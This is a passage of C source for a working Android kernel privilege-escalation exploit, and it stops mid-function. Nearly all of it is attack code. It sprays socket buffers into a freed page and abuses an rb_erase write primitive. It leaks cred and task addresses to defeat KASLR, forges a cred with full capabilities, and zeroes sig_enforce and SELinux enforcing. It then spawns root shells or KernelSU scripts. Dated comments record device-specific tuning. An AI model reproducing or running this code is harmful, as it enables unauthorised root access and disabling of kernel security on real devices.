 * that node would treat the system page contents as an rb_node and panic.
 */
static int scan_page_alloc_ours(const unsigned char *b, size_t n,
                                unsigned long long pfn)
{
    for (size_t i = 16; i + 12 <= n; i += 4)
    {
        int pid;

        if (u64(b, i) != pfn || (int)u32(b, i + 8) != 1)
            continue;
        if ((u32(b, i - 8) & 0xffff) != g_t_page_alloc)
            continue;
        pid = (int)u32(b, i - 4);
        for (int j = 0; j < SPRAY_THREADS; j++)
            if (pid == atomic_load(&g_spray_tids[j]))
                return 1;
    }
    return 0;
}

static void *spray_thread(void *x)
{
    struct spray_arg *a = x;
    int w = 0;

    atomic_store(&g_spray_tids[a->idx], (int)syscall(SYS_gettid));
    pin(a->cpu);
    while (!atomic_load(&g_burst))
        sched_yield();
    /*
     * Spray continuously across the exec/free window.  The victim page is
     * freed during execve (before the zombie is reaped), so one uninterrupted
     * burst is more reliable than a two-phase split that can pause in the
     * middle of the window.  A small sleep keeps the parent's trace scan in
     * step with the spray so it stops soon after the victim page is taken,
     * leaving the buddy clean for the next plant.
     */
    while (!atomic_load(&g_stop_spray) && w < SPRAY_PRE + SPRAY_POST)
    {
        int k = a->sock_first + (w % a->sock_count);

        (void)write(g_pool[k][0], a->payload, SOCKBUF);
        w++;
        usleep(50);
    }
    return NULL;
}

static void run_plant(unsigned long long target, int tag, int mode,
                      struct plant_res *res, unsigned char *raw)
{
    unsigned long long ptrs[NTIMERS];
    unsigned long long pfn = 0, slab_pfn = 0;
    unsigned char *payload = NULL;
    pthread_t th[SPRAY_THREADS];
    struct spray_arg args[SPRAY_THREADS];
    int ready_p[2], ack_p[2], tid_p[2], timer_go[2];
    memset(res, 0, sizeof(*res));
    if (pipe(ready_p) || pipe(ack_p) || pipe(tid_p) || pipe(timer_go))
    {
        logf("[-] plant%d pipe failed\n", tag);
        return;
    }
    pid_t T = fork();
    if (T < 0)
    {
        logf("[-] plant%d fork failed\n", tag);
        return;
    }
    if (T == 0)
    {
        close(ready_p[0]);
        close(ack_p[1]);
        close(tid_p[0]);
        close(timer_go[1]);
        g_ready_w = ready_p[1];
        g_ack_r = ack_p[0];
        g_tid_w = tid_p[1];
        g_timer_go_r = timer_go[0];
        run_target();
        _exit(115);
    }
    close(ready_p[1]);
    close(ack_p[0]);
    close(tid_p[1]);
    close(timer_go[0]);
    g_timer_go_w = timer_go[1];
    char ch;
    if (read(ready_p[0], &ch, 1) != 1)
    {
        logf("[-] plant%d trigger never ready\n", tag);
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        return;
    }
    trace_start();
    if (write(ack_p[1], "A", 1) != 1)
        logf("[-] ack failed\n");
    int etid = 0;
    if (read(tid_p[0], &etid, sizeof(etid)) != sizeof(etid))
        logf("[-] exec tid not received\n");

    /*
     * The exec thread is paused after creating its 4096 timers.  Capture V,
     * the slab pfn and the linear-map base now, before the exec/free, so the
     * spray is already running when the victim slab returns to the buddy.
     */
    long n = read_cpu(g_cpu, raw, 40u << 20);
    unsigned long long kept[NTIMERS];
    unsigned long long V = 0, site0 = 0;
    unsigned long long vslab;
    int nrec, nkeep = 0, slab_own = 0, free_seen = 0;

    nrec = n > 0 ? scan_timer_allocs(raw, (size_t)n, etid, ptrs, NTIMERS,
                                     &site0)
                 : 0;
    if (!nrec || !site0)
    {
        trace_stop();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        logf("[-] plant%d victim not captured (recs=%d)\n", tag, nrec);
        return;
    }
    {
        int ns = 0, np = 0;
        unsigned long long base;

        base = plant_base(raw, (size_t)n, etid, ptrs, nrec, &ns, &np);
        if (!base)
            base = g_base;
        if (!base || base < 0xffffff0000000000ULL ||
            base > 0xffffffc000000000ULL)
        {
            trace_stop();
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            logf("[-] plant%d bad base=%#llx ns=%d np=%d recs=%d\n",
                 tag, base, ns, np, nrec);
            return;
        }
        g_base = base;
        /*
         * The linear map is [base, 0xffffffc000000000) on this VA layout;
         * physical RAM is sparse and extends well past 16 GiB, so do not
         * bound by RAM size.  A pointer outside this window is a stale
         * kmem record or a mis-scanned site collision and must not shift
         * the victim index.
         */
        for (int i = 0; i < nrec; i++)
            if (ptrs[i] >= base && ptrs[i] < 0xffffffc000000000ULL)
                kept[nkeep++] = ptrs[i];
        logf("[+] plant%d base=%#llx slabs=%d pfns=%d recs=%d kept=%d\n",
             tag, base, ns, np, nrec, nkeep);
    }
    if (nkeep <= VICTIM_IDX)
    {
        trace_stop();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        logf("[-] plant%d victim index missing (kept=%d)\n", tag, nkeep);
        return;
    }
    V = kept[VICTIM_IDX];
    vslab = V & ~0x1fffULL;
    for (int i = 0; i < nkeep; i++)
        if ((kept[i] & ~0x1fffULL) == vslab)
            slab_own++;
    pfn = (V - g_base) >> 12;
    slab_pfn = pfn & ~1ULL;
    g_slide = site0 - STATIC_TIMER_SITE;

    {
        size_t off = (size_t)((V & 0x1fff) + 0x78);

        payload = malloc(SOCKBUF);
        if (!payload)
        {
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            return;
        }
        if (mode == 2)
        {
            unsigned long long page = V & ~0x1fffULL;
            size_t blob = 0, cand[] = {0x1f00, 0x1000, 0x1800, 0x800,
                                       0x100, 0x0};
            int fit = 0;

            if (off + 0xb0 > 0x2000)
            {
                logf("[-] plant%d fake cred spills off=%#zx; retryable\n",
                     tag, off);
                kill(T, SIGKILL);
                waitpid(T, NULL, 0);
                free(payload);
                payload = NULL;
                res->retry = 1;
                return;
            }
            for (size_t i = 0; i < sizeof(cand) / sizeof(cand[0]); i++)
            {
                size_t b = cand[i];

                if (b + 0x40 > 0x2000)
                    continue;
                if (b + 0x40 <= off || off + 0xb0 <= b)
                {
                    blob = b;
                    fit = 1;
                    break;
                }
            }
            if (!fit)
            {
                kill(T, SIGKILL);
                waitpid(T, NULL, 0);
                free(payload);
                payload = NULL;
                res->retry = 1;
                return;
            }
            build_payload(payload, off, V + 0x78, target);
            /*
             * 6.1 cred 是 4 字节紧凑布局（BTF）：
             *   usage@0x0 uid@0x4 gid@0x8 suid@0xc sgid@0x10 euid@0x14
             *   egid@0x18 fsuid@0x1c fsgid@0x20 securebits@0x24 caps@0x28..0x50
             * rb_node 覆盖: parent@0x0..0x8(usage+uid)、rb_right@0x8..0x10
             *   (gid+suid=0)、rb_left@0x10..0x18(sgid+euid=target, dirty)。
             * 只显式写 rb_node 未覆盖的字段；uid/sgid/euid 由后续零写修复。
             */
            *(unsigned int *)(payload + off + 0x18) = 0; /* egid */
            *(unsigned int *)(payload + off + 0x1c) = 0; /* fsuid */
            *(unsigned int *)(payload + off + 0x20) = 0; /* fsgid */
            *(unsigned int *)(payload + off + 0x24) = 0; /* securebits */
            for (int i = 0; i < 5; i++)
                *(unsigned long long *)(payload + off + 0x28 + i * 8) =
                    FULLCAP; /* inh/prm/eff/bset/ambient */
            *(unsigned long long *)(payload + off + 0x78) =
                page + blob; /* security */
            *(unsigned long long *)(payload + off + 0x80) =
                ROOT_USER_STATIC + g_slide; /* user */
            *(unsigned long long *)(payload + off + 0x88) =
                INIT_USER_NS_STATIC + g_slide; /* user_ns */
            *(unsigned long long *)(payload + off + 0x90) =
                INIT_UCOUNTS_STATIC + g_slide; /* ucounts */
            *(unsigned long long *)(payload + off + 0x98) =
                INIT_GROUPS_STATIC + g_slide; /* group_info */
            *(unsigned int *)(payload + blob + SELINUX_BLOB_OFF) =
                SELINUX_SID_KERNEL;
            *(unsigned int *)(payload + blob + SELINUX_BLOB_OFF + 4) =
                SELINUX_SID_KERNEL;
            logf("[+] plant%d fake cred off=%#zx blob=%#zx sec=%#llx\n",
                 tag, off, blob, page + blob);
        }
        else if (mode == 3)
        {
            /* 把 parent 设成想要的任意值；rb_erase 会把它写到 target。
             * __rb_parent() 会做 & ~3，所以值必须 4 字节对齐。 */
            build_payload(payload, off, g_write_val, target);
            logf("[+] plant%d mode3 write val=%#llx -> target=%#llx\n",
                 tag, g_write_val, target);
        }
        else
        {
            build_payload(payload, off, 0, target);
        }
        slab_usage("pre-exec");
        logf("[+] plant%d V=%#llx A=%#llx pfn=%#llx slab=%#llx slide=%#llx "
             "recs=%d slab_own=%d/32 base=%#llx\n",
             tag, V, V + 0x78, pfn, slab_pfn, g_slide, nrec, slab_own,
             g_base);
    }

    atomic_store(&g_burst, 0);
    atomic_store(&g_burst2, 0);
    atomic_store(&g_stop_spray, 0);
    {
        int per = g_pool_n / SPRAY_THREADS;

        for (int i = 0; i < SPRAY_THREADS; i++)
        {
            args[i].payload = payload;
            args[i].sock_first = i * per;
            args[i].sock_count = per;
            args[i].cpu = i;
            args[i].idx = i;
            atomic_store(&g_spray_tids[i], -1);
            pthread_create(&th[i], NULL, spray_thread, &args[i]);
        }
    }
    /*
     * Start the spray before releasing the race: the victim page is freed
     * during execve, before the target reaps as a zombie, so waiting for the
     * zombie would miss the free window and lose the page to other callers.
     */
    atomic_store(&g_burst, 1);
    if (g_timer_go_w >= 0)
    {
        if (write(g_timer_go_w, "x", 1) != 1)
            logf("[-] timer go failed\n");
        close(g_timer_go_w);
        g_timer_go_w = -1;
    }

    siginfo_t si;
    if (wait_zombie(T, &si))
    {
        atomic_store(&g_stop_spray, 1);
        atomic_store(&g_burst2, 1);
        for (int i = 0; i < SPRAY_THREADS; i++)
            pthread_join(th[i], NULL);
        trace_stop();
        logf("[-] plant%d no zombie; holding child\n", tag);
        g_held++;
        return;
    }
    logf("[+] plant%d target=%d etid=%d zombie code=%d status=%d\n",
         tag, T, etid, si.si_code, si.si_status);
    if (si.si_code != CLD_KILLED)
    {
        atomic_store(&g_stop_spray, 1);
        atomic_store(&g_burst2, 1);
        for (int i = 0; i < SPRAY_THREADS; i++)
            pthread_join(th[i], NULL);
        trace_stop();
        if (si.si_code == CLD_EXITED)
        {
            int st = 0;

            /* execve succeeded: no stale node, safe to reap and retry. */
            waitpid(T, &st, 0);
            logf("[-] plant%d exec succeeded (status=%d); retryable\n",
                 tag, si.si_status);
            res->retry = 1;
            free(payload);
            return;
        }
        logf("[-] plant%d reap status not SIGKILL; holding zombie\n", tag);
        g_held++;
        return;
    }
    /*
     * Phase 1 is already spraying.  When the victim page is freed, release
     * phase 2 immediately; detecting the free before the allocation would
     * otherwise leave the page to the next caller.
     */
    long t1 = now_ms();
    int hit = 0;

    while (!hit && now_ms() - t1 < 15000)
    {
        for (int cpu = 0; cpu < 8 && !hit; cpu++)
        {
            long m = read_fd(g_rawfd[cpu], raw, 32u << 20);

            if (m <= 0)
                continue;
            if (scan_page_alloc_ours(raw, (size_t)m, slab_pfn))
            {
                hit = 1;
            }
            else if (!free_seen &&
                     scan_page_free(raw, (size_t)m, slab_pfn))
            {
                free_seen = 1;
                atomic_store(&g_burst2, 1);
            }
        }
        if (!hit)
            usleep(50);
    }
    atomic_store(&g_stop_spray, 1);
    atomic_store(&g_burst2, 1);
    for (int i = 0; i < SPRAY_THREADS; i++)
        pthread_join(th[i], NULL);
    trace_stop();
    for (int cpu = 0; cpu < 8 && !hit; cpu++)
    {
        long m = read_fd(g_rawfd[cpu], raw, 32u << 20);

        if (m > 0 && scan_page_alloc_ours(raw, (size_t)m, slab_pfn))
            hit = 1;
    }
    logf("[+] plant%d free_seen=%d burst hit=%d after %ldms\n",
         tag, free_seen, hit, now_ms() - t1);
    if (!hit)
    {
        logf("[-] plant%d burst missed; holding zombie, retryable\n", tag);
        g_held++;
        res->retry = 1;
        return;
    }

    usleep(1000);
    int st = 0;
    waitpid(T, &st, 0);
    logf("[+] plant%d reaped status=%#x\n", tag, st);
    res->A = V + 0x78;
    res->ok = 1;
    logf("[+] plant%d write mode=%s target=%#llx\n", tag,
         mode == 2 ? "fake" : "zero", target);
    free(payload);
}

/*
 * The child execs this binary so that it owns a private real cred.  The exec
 * allocation is captured from the kmem trace; the child then blocks on fd 3
 * and reports readiness on fd 4.  On success it returns the cred address and
 * hands the pipe fds to the caller.
 */
static unsigned long long leak_cred(unsigned char *raw,
                                    pid_t *out_pid, int *out_go, int *out_st,
                                    int shell_mode,
                                    unsigned long long *task_out)
{
    for (int attempt = 0; attempt < 4; attempt++)
    {
        int go[2], st[2];
        pid_t p;
        long n;
        int c = 0, hello = 0, tc = 0;
        unsigned long long R = 0, site = 0, task = 0;

        if (pipe(go) || pipe(st))
            return 0;
        /*
         * Start tracing before fork so copy_process()'s task_struct
         * allocation is in the buffer.  The exec cred allocation follows.
         */
        trace_start();
        p = fork();
        if (p == 0)
        {
            int g2, s2;
            char ch;

            close(go[1]);
            close(st[0]);
            g2 = fcntl(go[0], F_DUPFD, 20);
            s2 = fcntl(st[1], F_DUPFD, 20);
            if (g2 < 0 || s2 < 0)
                _exit(125);
            close(go[0]);
            close(st[1]);
            dup2(g2, 3);
            close(g2);
            dup2(s2, 4);
            close(s2);
            pin(g_cpu);
            if (read(3, &ch, 1) != 1)
                _exit(126);
            {
                const char *cmode = shell_mode ? "shell" : (g_fake_stage ? "fake" : "verify");
                char *const av[] = {(char *)"/proc/self/exe", (char *)"wait",
                                    (char *)cmode, NULL};
                char *const ep[] = {(char *)"PATH=/system/bin:/system/xbin", NULL};

                execve("/proc/self/exe", av, ep);
            }
            _exit(127);
        }
        if (p < 0)
        {
            close(go[0]);
            close(go[1]);
            close(st[0]);
            close(st[1]);
            return 0;
        }
        close(go[0]);
        close(st[1]);
        if (write(go[1], "A", 1) != 1)
            logf("[!] leak go write failed\n");
        usleep(50000);
        trace_stop();
        n = read_cpu(g_cpu, raw, 40u << 20);
        if (n > 0)
        {
            c = scan_cred_allocs(raw, (size_t)n, (int)p, &site, &R);
            tc = scan_task_allocs(raw, (size_t)n, getpid(), &task);
        }
        if (R && (!g_fake_stage || task))
        {
            struct pollfd pf = {.fd = st[0], .events = POLLIN};

            if (poll(&pf, 1, 2000) > 0 &&
                read(st[0], &hello, sizeof(hello)) == sizeof(hello) &&
                hello == CHILD_HELLO)
            {
                logf("[cred] attempt=%d child=%d R=%#llx site_low=%#llx "
                     "recs=%d task=%#llx task_recs=%d\n",
                     attempt, p, R, site & 0x1fffff, c, task, tc);
                *out_pid = p;
                *out_go = go[1];
                *out_st = st[0];
                *task_out = task;
                return R;
            }
        }
        logf("[cred] attempt=%d child=%d R=%#llx hello=%#x recs=%d "
             "task=%#llx task_recs=%d failed\n",
             attempt, p, R, hello, c, task, tc);
        close(go[1]);
        close(st[0]);
        kill(p, SIGKILL);
        waitpid(p, NULL, 0);
    }
    return 0;
}

/* DIAG: 独立文件写，绕开 stdout 与 fd4，用于定位 child 死亡点 */
static void diagw(const char *fmt, ...)
{
    char b[256];
    va_list ap;
    int n = 0, fd;

    va_start(ap, fmt);
    n = vsnprintf(b, sizeof(b), fmt, ap);
    va_end(ap);
    fd = open("/data/local/tmp/work2/diag.txt",
              O_WRONLY | O_CREAT | O_APPEND, 0666);
    if (fd >= 0)
    {
        (void)!write(fd, b, (size_t)n);
        close(fd);
    }
    /* 双写 stderr：万一 open 失效也能从 fake.log 看到 */
    (void)!write(2, b, (size_t)n);
}

static int wait_child_main(const char *mode)
{
    struct child_report rep;
    char ch;
    int hello = CHILD_HELLO;
    int busy = 0;

    diagw("W1_enter pid=%d mode=%s\n", (int)getpid(), mode);
    pin(g_cpu);
    diagw("W2_pinned cpu=%d\n", g_cpu);
    if (write(4, &hello, sizeof(hello)) != sizeof(hello))
    {
        diagw("W3_hello_FAILED errno=%d\n", errno);
        _exit(130);
    }
    diagw("W4_hello_ok waiting_go\n");
    /*
     * go 通道从 pipe 改为文件信箱：pipe 在多重 fork/spray 之后
     * 会出现"写成功但读端收不到"的诡异状态，改用文件可完全绕开。
     */
    {
        int tries = 0, got = 0;

        /*
         * 900 x 500ms = 450s。轮询必须慢：child 此刻 cred 悬空，
         * 每次 open() 都会解引用 current_cred()->security，
         * 频率越高越快把自己搞死。
         * 父进程 stage 顺序 (19.16): warmup -> sig_enforce -> selinux(-7,
         * 无桶修复) -> fakecred -> uidfix -> sgidfix。selinux 提前清零后
         * child 的 open() 在 Permissive 下全部放行, 不再是 450s 苦等。
         */
        diagw("W4b_enter_poll\n");
        for (tries = 0; tries < 900; tries++)
        {
            int gf = open("/data/local/tmp/work2/go.flag", O_RDONLY);

            if (gf >= 0)
            {
                close(gf);
                got = 1;
                break;
            }
            usleep(500000);
        }
        diagw("W5r_filemail got=%d tries=%d (%dms)\n",
              got, tries, tries * 500);
        if (!got)
        {
            diagw("W5_go_FAILED timeout\n");
            _exit(131);
        }
        diagw("W6_got_go\n");
    }
    /* close(3) 可能触发 inode/cred 相关路径，改为故意泄漏：进程即将 exec 或退出 */

    /*
     * 关键修正：拿到 go 之后不能做任何 cred 相关 syscall。
     * task->cred 此刻已指向 slab 里的伪造 cred，getuid/geteuid 会解引用
     * current_cred()->security，直接把自己弄死（这就是之前 W5r/W6 之后
     * 进程消失的真因，不是 pipe 问题）。
     * 所以：什么都不问，直接进入 fork+exec 交接。
     */
    memset(&rep, 0, sizeof(rep));
    rep.magic = CHILD_MAGIC;
    rep.uid = -1;   /* 未探测，交给 worker 日志去证明 */
    rep.euid = -1;
    diagw("W7_skip_getuid (cred is fake now)\n");
    logf("[child] woke (uid probe skipped: fake cred)\n");

    if (!strcmp(mode, "fake"))
    {
        char *const envp[] = {
            (char *)"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
            (char *)"HOME=/", (char *)"TMPDIR=/data/local/tmp",
            (char *)"ANDROID_DATA=/data", (char *)"ANDROID_ROOT=/system",
            NULL};
        int st = 0;
        pid_t w;

        /* DIAG: 绕开 stdout 与 fd4，用独立文件记录 child 存活 */
        {
            int df = open("/data/local/tmp/work2/diag.txt",
                          O_WRONLY | O_CREAT | O_APPEND, 0666);
            if (df >= 0)
            {
                char db[200];
                int dn = snprintf(db, sizeof(db),
                                  "child_alive uid=%d euid=%d ctx=%s\n",
                                  rep.uid, rep.euid, "?");
                (void)!write(df, db, (size_t)dn);
                close(df);
            }
        }
        {
            char rb[160];
            int rn2 = snprintf(rb, sizeof(rb),
                               "REPORT uid=%d euid=%d magic=%#x\n",
                               rep.uid, rep.euid, rep.magic);
            int rf = open("/data/local/tmp/work2/report.txt",
                          O_WRONLY | O_CREAT | O_TRUNC, 0666);
            if (rf >= 0)
            {
                (void)!write(rf, rb, (size_t)rn2);
                close(rf);
            }
        }
        (void)write(4, &rep, sizeof(rep));
        close(4);
        logf("[fake] child uid=%d euid=%d; forking worker\n",
             rep.uid, rep.euid);
        w = fork();
        if (w < 0)
        {
            int df = open("/data/local/tmp/work2/diag.txt",
                          O_WRONLY | O_CREAT | O_APPEND, 0666);
            if (df >= 0)
            {
                char db[120];
                int dn = snprintf(db, sizeof(db), "FORK_FAILED errno=%d\n", errno);
                (void)!write(df, db, (size_t)dn);
                close(df);
            }
        }
        if (w == 0)
        {
            static const char *const cand[] = {
                "/data/local/tmp/work2/root_stage.sh",
                "/data/local/tmp/work2/ksu_run.sh",
                "/data/local/tmp/ksu_run.sh"};
            int lf;

            for (int ci = 0; ci < 3; ci++)
            {
                char *const av[] = {(char *)"sh", (char *)cand[ci], NULL};

                if (access(cand[ci], R_OK) != 0)
                    continue;
                execve("/system/bin/sh", av, envp);
            }
            lf = open("/data/local/tmp/worker_fail.log",
                      O_WRONLY | O_CREAT | O_TRUNC, 0666);
            if (lf >= 0)
            {
                char b[160];
                int n = snprintf(b, sizeof(b),
                                 "exec failed errno=%d w2=%d run=%d stage=%d\n",
                                 errno,
                                 (int)access(cand[0], R_OK),
                                 (int)access(cand[1], R_OK),
                                 (int)access(cand[2], R_OK));
                (void)!write(lf, b, (size_t)n);
                close(lf);
            }
            _exit(127);
        }
        if (w > 0)
            waitpid(w, &st, 0);
        logf("[fake] worker exit=%#x\n", st);
        _exit(0);
    }

    /*
     * Plant 1 zeroes uid+gid only; egid is still 2000.  If it stays that way
     * across execve(), cap_bprm's setgid downgrade intersects permitted with
     * the old (empty) set and the expanded bset never becomes effective.
     */
    errno = 0;
    {
        long sg = syscall(SYS_setresgid, 0, 0, 0);

        logf("[child] setresgid(0)=%ld errno=%d\n", sg, errno);
    }
    errno = 0;
    rep.setuid_ret = (int)syscall(SYS_setuid, 0);
    rep.setuid_errno = errno;
    {
        uid_t ru = 0, eu = 0, su = 0;

        getresuid(&ru, &eu, &su);
        rep.ruid = (int)ru;
        rep.reuid = (int)eu;
        rep.rsuid = (int)su;
    }
    (void)write(4, &rep, sizeof(rep));
    close(4);
    logf("[child] setuid(0)=%d errno=%d resuid=%d/%d/%d\n",
         rep.setuid_ret, rep.setuid_errno, rep.ruid, rep.reuid, rep.rsuid);
    if (rep.setuid_ret != 0)
    {
        logf("[-] setuid(0) failed; not running a shell\n");
        _exit(4);
    }

    {
        char *const envp[] = {
            (char *)"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
            (char *)"HOME=/", (char *)"TMPDIR=/data/local/tmp",
            (char *)"ANDROID_DATA=/data", (char *)"ANDROID_ROOT=/system",
            NULL};

        if (!strcmp(mode, "shell"))
        {
            char *const av[] = {(char *)"sh", (char *)"-i", NULL};

            execve("/system/bin/sh", av, envp);
        }
        else
        {
            char *const av[] = {(char *)"sh", (char *)"-c",
                                (char *)"id; cat /proc/self/attr/current 2>/dev/null; "
                                        "echo ROOT_SHELL_OK",
                                NULL};

            execve("/system/bin/sh", av, envp);
        }
    }
    logf("[-] shell exec failed errno=%d\n", errno);
    _exit(5);
}

int main(int argc, char **argv)
{
    unsigned char *raw;
    int shell_mode = 0, leak_only = 0, ids_only = 0, g_repair = 0;

    setvbuf(stdout, NULL, _IONBF, 0);
    if (argc > 1 && !strcmp(argv[1], "wait"))
        return wait_child_main(argc > 2 ? argv[2] : "verify");

    if (argc > 1 && !strcmp(argv[1], "shell"))
        shell_mode = 1;
    if (argc > 1 && !strcmp(argv[1], "leak"))
        leak_only = 1;
    if (argc > 1 && !strcmp(argv[1], "ids"))
        ids_only = 1;
    if (argc > 1 && !strcmp(argv[1], "repair"))
        g_repair = 1;
    g_no_selinux = getenv("NOSEL") != NULL;   /* NOSEL=1 跳过 selinux 写(带桶255修复) */ if (argc > 1 && !strcmp(argv[1], "fake"))
        g_fake_stage = 1;

    raw = malloc(40u << 20);
    if (!raw)
        return 1;
    if (argc > 2 && !strcmp(argv[1], "cpu"))
        g_cpu = atoi(argv[2]);

    if (argv[0] && argv[0][0] == '\0')
        _exit(42);

    /* Banner: never reached by the internal "wait" child (early return above)
     * nor by the argv[0]=="" exec threads (_exit above). */
    printf("build ROL-W60 port nosel=%d\n", g_no_selinux);
    printf("禁止倒卖\n");
    printf("禁止用于付费服务\n");
    printf("不要用来开挂\n");

    {
        struct rlimit rl;

        if (!getrlimit(RLIMIT_NOFILE, &rl))
        {
            rl.rlim_cur = rl.rlim_max;
            if (rl.rlim_cur > 65536)
                rl.rlim_cur = 65536;
            (void)setrlimit(RLIMIT_NOFILE, &rl);
        }
    }

    pin(g_cpu);
    logf("[+] pid=%d cpu=%d\n", getpid(), g_cpu);
    enable_events();
    kick_rss();
    usleep(50000);

    if (discover_page_types(raw) != 0)
        return 1;
    if (ids_only)
        return 0;

    g_base = calibrate_base(raw);
    if (!g_base)
    {
        logf("[-] base calibration failed\n");
        return 1;
    }
    prefill_timers(PREFILL_TIMERS);

    pid_t C = -1;
    int go_fd = -1, st_fd = -1;
    unsigned long long R = leak_cred(raw, &C, &go_fd, &st_fd, shell_mode,
                                     &g_child_task);
    if (!R)
    {
        logf("[-] cred leak failed\n");
        return 1;
    }
    logf("[+] child=%d cred=%#llx target=%#llx\n", C, R, R + 8);
    if (leak_only)
    {
        close(go_fd);
        close(st_fd);
        kill(C, SIGKILL);
        waitpid(C, NULL, 0);
        logf("[+] leak-only run complete\n");
        return 0;
    }
    if (g_fake_stage &&
        access("/data/local/tmp/work2/ksu_run.sh", R_OK) != 0 &&
        access("/data/local/tmp/ksu_run.sh", R_OK) != 0)
        write_ksu_script();
    ensure_pool();
    ensure_raw();

    if (!g_fake_stage)
    {
        struct plant_res r;
        memset(&r, 0, sizeof(r));
        for (int a = 0; a < 10 && !r.ok; a++)
        {
            logf("[+] plant attempt %d/10\n", a + 1);
            run_plant(R + CRED_UID_OFF, 1, 0, &r, raw);
        }
        if (!r.ok)
            park_forever("no successful plant");
    }
    else
    {
        struct plant_res fc;

        if (!g_child_task)
            park_forever("child task not leaked");
        memset(&fc, 0, sizeof(fc));
        /*
         * The self-parent erase takes the RB_EMPTY_NODE WARN; this profile's
         * panic_on_warn is 0.  The sysctl is only readable after SELinux is
         * off, so the WARN cannot be gated before this plant.
         *
         * Point task->cred at the reclaimed page.  The fake cred starts at
         * the stale node address; rb_erase dirties uid/gid with the target,
         * so one zero write repairs them.  suid/sgid keep the rb_left
         * target; the fake cred's full CAP_SETUID and euid 0 make that
         * irrelevant for the fork/exec handoff.
         */
        /*
         * 顺序调整：sig_enforce 必须最先写。
         * 此时 child 的 cred 还是「真的」，哪怕后续 plant 弄坏 fake cred 页，
         * 这一刀也已经落地。原本它排在 fake_cred 之后，白占一个 corrupt 窗口。
         */
        /*
         * g_slide 由 run_plant 内部的 trace 扫描算出，第一次 plant 之前是 0。
         * 若直接检查就会 "no KASLR slide" 退出。这里先做一次「无害零写」
         * 只为把 slide 逼出来：写 sig_enforce 自己的地址算出来之前，
         * 先拿 cred+uid 那个必然为 0 的字段当靶子（写 0 到 0 无副作用）。
         */
        if (!g_slide)
        {
            struct plant_res warm;

            logf("[+] warmup plant to obtain KASLR slide\n");
            memset(&warm, 0, sizeof(warm));
            for (int a = 0; a < 6 && !warm.ok; a++)
                run_plant(R + CRED_UID_OFF, 1, 0, &warm, raw);
            if (!warm.ok)
                park_forever("warmup plant failed");
            logf("[+] slide after warmup = %#llx\n", g_slide);
        }
        if (!g_slide)
            park_forever("no KASLR slide");
        if (stage_write(SIG_ENFORCE_STATIC + g_slide, 0,
                        "sig_enforce", raw, NULL))
            park_forever("sig_enforce write failed");
        /*
         * ★★★ 2026-11-28 (19.16): selinux 清零提前到 cred 写之前。
         *
         * 依据: 作者 4.10 payload 今早 10:57 在本机实测:
         *   [+] stage selinux target=0xffffffdbac22cdb1 mode=zero attempt=1/4
         *   [+] selinux enforcing 已清零（读回 0）
         * 之后整条链再没碰 sel_netport_hash, 也没崩。
         *
         * 地址 = STATE - 7 (不是 STATE + 0)。+0 会覆盖 initialized 字段,
         * 19.4 已实测 init 卡死。-7 只把 enforcing 那 1 字节清零, 保留其余。
         *
         * 【与旧代码的唯一差别 = 去掉桶255 修复】
         * 旧代码在 cred 写完之后才做 -7, 然后必须用 mode=3 把
         * bucket255.prev 修回自指值 —— 那个 mode=3 双写竞态正是 19.6
         * 连续 5 次 attempt 全死的阻塞点。
         * 现在提前到 cred 之前: enforcing 一旦清零, 后面所有 open()
         * 都放行, W4 不再需要 450s 轮询苦等, 桶255 也就没机会被踩
         * (幂等: 早清零 = 后续整条链都在 Permissive 下跑)。
         */
        if (g_fake_stage && !g_no_selinux)
        {
            /*
             * +0 with mode=3, VALUE PRESERVING (2026-11-29 00:20).
             *
             * selinux_state layout, device BTF id=20934 size=0x88:
             *   +0x00 enforcing        bool
             *   +0x01 checkreqprot     bool
             *   +0x02 initialized      bool
             *   +0x03 policycap[8]     EIGHT INDEPENDENT BOOLS, one per cap
             *   +0x0b android_netlink_route
             *   +0x0c android_netlink_getneigh
             *   +0x10 status_page
             *
             * Kernel-fixed order of policycap (selinuxfs.c policycap_names):
             *   [0] network_peer_controls   [1] open_perms
             *   [2] extended_socket_class   [3] always_check_network
             *   [4] cgroup_seclabel         [5] nnp_nosuid_transition
             *   [6] genfs_seclabel_symlinks [7] ioctl_skip_cloexec
             *
             * This device reports 1 for [0][1][2][5] and 0 for the rest.
             *
             * The old value 0x10000 was 00 00 01 00 00 00 00 00: it zeroed
             * policycap[0..2], three capabilities the running policy actually
             * negotiated. That is why +0 died faster than -7 — the LSM hooks
             * fell into degraded paths and tripped an internal assertion.
             *
             * 0x0000010101010000 is 00 00 01 01 01 01 00 00:
             *   +0x00 enforcing        = 0   (the whole point)
             *   +0x01 checkreqprot     = 0   (was already 0)
             *   +0x02 initialized      = 1   (was already 1)
             *   +0x03..+0x05 policycap = 1 1 1  (preserved)
             *   +0x06..+0x07 policycap = 0 0    (was already 0)
             * policycap[5] sits at +0x08 and is not even touched by this write.
             *
             * Low 4 bytes are 0x01010000, so the mode=3 4-byte alignment holds.
             */
            g_write_val = 0x0000010101010000ULL;
            if (stage_write(SELINUX_STATE_STATIC + g_slide, 3,
                            "selinux", raw, NULL))
                park_forever("early selinux write failed");
            logf("[+] selinux enforcing -> 0 (+0 mode3 val=%#llx policycap preserved)\n",
                 g_write_val);
        }
        /*
         * ★ A 方案（18.8）：fake cred 双刀, 不再用 init_cred。
         * init_cred 直写已两次实测判死（18.4）: cred 是引用计数对象,
         * put_cred() 退路径把它减到 0 就内核 BUG。
         * fake cred 是我们持有的 slab 页, 没有引用计数问题, 实测能活。
         *
         * 18.6 矛盾的解: 旧版 mode=2 只写到一个槽——
         *   resuid=0/0/0 (读 real_cred)   => 假页内容正确, uid 确实是 0
         *   getuid()=2000 (读 cred)       => cred 槽没被改
         * 即 mode=2 落在 real_cred(0x830), cred(0x838) 没碰。
         *
         * 修正: 主刀 mode=2 直接写 task->cred (0x838);
         * 第二刀用 mode=3 把同一假页地址补到 real_cred (0x830),
         * 两槽指向同一张我们自己持有的页, 内核一致性满足,
         * put_cred 也不碰外部对象。顺序: 先 cred(权限/继承读这个),
         * 再 real_cred。若第二刀竞态失败, 进程仍处于 "cred 领先"
         * 的 seteuid(0) 等价状态, 内核容忍, 不致命。
         */
        {
            static const char *what = "fakecred";
            struct plant_res fc;

